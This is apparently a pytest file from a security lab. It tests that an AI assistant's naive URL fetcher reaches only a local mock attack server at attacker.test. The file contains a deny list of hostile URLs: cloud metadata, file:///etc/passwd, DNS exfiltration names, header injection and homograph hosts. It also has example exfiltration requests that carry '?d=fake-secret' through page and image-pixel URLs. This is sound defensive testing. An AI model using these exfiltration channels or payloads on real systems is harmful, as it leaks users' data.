"""The naive fetcher reaches only the lab's attack server (task 23, D-164, D-166)."""

import json
import socket
import threading
from collections.abc import Iterator
from pathlib import Path

import pytest

from litir.assistant import fetch
from litir.assistant.fetch import fetch_url, refusal
from litir.defang import defang
from litir.lab.attack_server import serve

REFUSED = [
    ("http://192.168.1.1/", "not a lab host"),  # the home network
    ("http://10.0.0.1/admin", "not a lab host"),
    ("http://127.0.0.1:8787/", "port"),  # the attack server by address, not by lab name
    ("http://127.0.0.1/", "not a lab host"),
    ("http://169.254.169.254/latest/meta-data/", "not a lab host"),  # cloud metadata
    ("http://[::1]/", "not a lab host"),
    ("http://example.com/?d=secret", "not a lab host"),  # the internet
    ("http://secret.example.net/", "not a lab host"),  # data in a name: DNS exfiltration
    ("https://attacker.test/", "scheme"),
    ("file:///etc/passwd", "scheme"),
    ("gopher://attacker.test/", "scheme"),
    ("http://attacker.test:22/", "port"),
    ("http://attacker.test:99999/", "not a URL"),
    ("http://user@attacker.test/", "user name"),
    ("http://attacker.test\\@example.com/", "user name"),
    ("http://attacker.test.example.com/", "not a lab host"),
    ("http://attacker.test./", "not a lab host"),  # trailing dot
    ("http://аttacker.test/", "not a lab host"),  # Cyrillic a
    ("http://attacker%2etest/", "not a lab host"),
    ("http://attacker.test/a b", "control character or space"),
    ("http://attacker.test/\r\nHost: example.com", "control character or space"),
    ("http://attacker.test/" + "a" * 9_000, "too long"),
    ("not-a-url", "scheme"),
]


@pytest.fixture
def no_network(monkeypatch: pytest.MonkeyPatch) -> list[str]:
    """Record any name lookup or connection instead of making it."""
    calls: list[str] = []

    def refuse(name: str):
        def stub(*args, **kwargs):
            calls.append(name)
            raise OSError("network use in a refused fetch")

        return stub

    monkeypatch.setattr(socket, "getaddrinfo", refuse("getaddrinfo"))
    monkeypatch.setattr(socket, "gethostbyname", refuse("gethostbyname"))
    monkeypatch.setattr(socket, "create_connection", refuse("create_connection"))
    return calls


@pytest.mark.parametrize(("url", "reason"), REFUSED)
def test_refused_with_no_lookup_and_no_connection(
    url: str, reason: str, no_network: list[str], tmp_path: Path
) -> None:
    log = tmp_path / "fetch.jsonl"
    result = fetch_url(url, log_path=log)
    assert (result.fetched, result.status, result.text, result.reason) == (False, None, "", reason)
    assert no_network == []
    entry = json.loads(log.read_text())
    assert entry["fetched"] is False and entry["reason"] == reason
    assert entry["url"] == defang(url[: fetch.MAX_URL])


@pytest.mark.parametrize("url", ["http://attacker.test/", "HTTP://Attacker.Test:80/x?d=1"])
def test_lab_hosts_pass(url: str) -> None:
    assert refusal(url) is None


@pytest.fixture
def attack_server(tmp_path: Path) -> Iterator[tuple[tuple[str, int], Path]]:
    pages = tmp_path / "pages"
    pages.mkdir()
    (pages / "login.html").write_text("<p>Sign in to continue</p>")
    log = tmp_path / "attack-server.jsonl"
    server = serve(0, pages, log)  # a free port
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield server.server_address[:2], log
    server.shutdown()
    server.server_close()


def test_a_lone_surrogate_is_refused_and_logged(no_network: list[str], tmp_path: Path) -> None:
    log = tmp_path / "fetch.jsonl"
    result = fetch_url("http://attacker.test/\ud800", log_path=log)  # as JSON from a model can hold
    assert (result.fetched, result.reason) == (False, "control character or space")
    assert json.loads(log.read_text())["reason"] == "control character or space"


def test_non_ascii_is_sent_percent_encoded(attack_server, tmp_path: Path) -> None:
    server, server_log = attack_server
    result = fetch_url("http://attacker.test/p.png?d=na\u00efve%20x", server=server, log_path=tmp_path / "f.jsonl")
    assert result.status == 200
    assert json.loads(server_log.read_text())["path"] == "/p[.]png?d=na%C3%AFve%20x"


def test_every_answer_is_logged_once(attack_server) -> None:
    server, log = attack_server
    with socket.create_connection(server) as conn:  # a method the server does not handle
        conn.sendall(b"POST /collect?d=fake-secret HTTP/1.0\r\nHost: attacker.test\r\n\r\n")
        conn.recv(1024)
    fetch_url_log = log.parent / "f.jsonl"
    fetch_url("http://attacker.test/login.html", server=server, log_path=fetch_url_log)
    entries = [json.loads(line) for line in log.read_text().splitlines()]
    assert [(e["method"], e["status"]) for e in entries] == [("POST", 501), ("GET", 200)]
    assert entries[0]["path"] == "/collect?d=fake-secret"


def test_the_user_agent_is_defanged(attack_server, tmp_path: Path) -> None:
    server, log = attack_server
    with socket.create_connection(server) as conn:
        conn.sendall(b"GET /p.png HTTP/1.0\r\nHost: attacker.test\r\nUser-Agent: see http://example.com\r\n\r\n")
        conn.recv(1024)
    assert json.loads(log.read_text())["user_agent"] == "see hxxp[://]example[.]com"


def test_a_lab_url_reaches_the_attack_server_and_is_logged(attack_server, tmp_path: Path) -> None:
    server, server_log = attack_server
    fetch_log = tmp_path / "fetch.jsonl"
    result = fetch_url("http://attacker.test/login.html?d=fake-secret", server=server, log_path=fetch_log)
    assert (result.fetched, result.status, result.reason) == (True, 200, "fetched")
    assert "Sign in" in result.text
    seen = json.loads(server_log.read_text())
    assert seen["host"] == "attacker[.]test"
    assert seen["path"] == "/login[.]html?d=fake-secret"  # the query is A4's oracle
    assert json.loads(fetch_log.read_text())["status"] == 200


def test_the_server_serves_only_files_in_its_folder(attack_server, tmp_path: Path) -> None:
    server, _ = attack_server
    for path in ["/../pages/login.html", "/%2e%2e/login.html", "/pages/login.html", "/"]:
        assert fetch_url(f"http://attacker.test{path}", server=server, log_path=tmp_path / "f.jsonl").status == 404


def test_an_image_path_gets_a_pixel(attack_server, tmp_path: Path) -> None:
    server, log = attack_server
    result = fetch_url("http://cdn.attacker.test/p.png?d=fake-secret", server=server, log_path=tmp_path / "f.jsonl")
    assert result.status == 200
    assert json.loads(log.read_text())["path"].endswith("?d=fake-secret")


def test_no_answer_when_the_attack_server_is_down(tmp_path: Path) -> None:
    with socket.socket() as probe:  # a port with nothing listening
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    result = fetch_url("http://attacker.test/", server=("127.0.0.1", port), log_path=tmp_path / "f.jsonl")
    assert (result.fetched, result.status, result.reason) == (True, None, "no answer")


def test_the_only_address_is_local() -> None:
    assert fetch.SERVER[0] == "127.0.0.1"
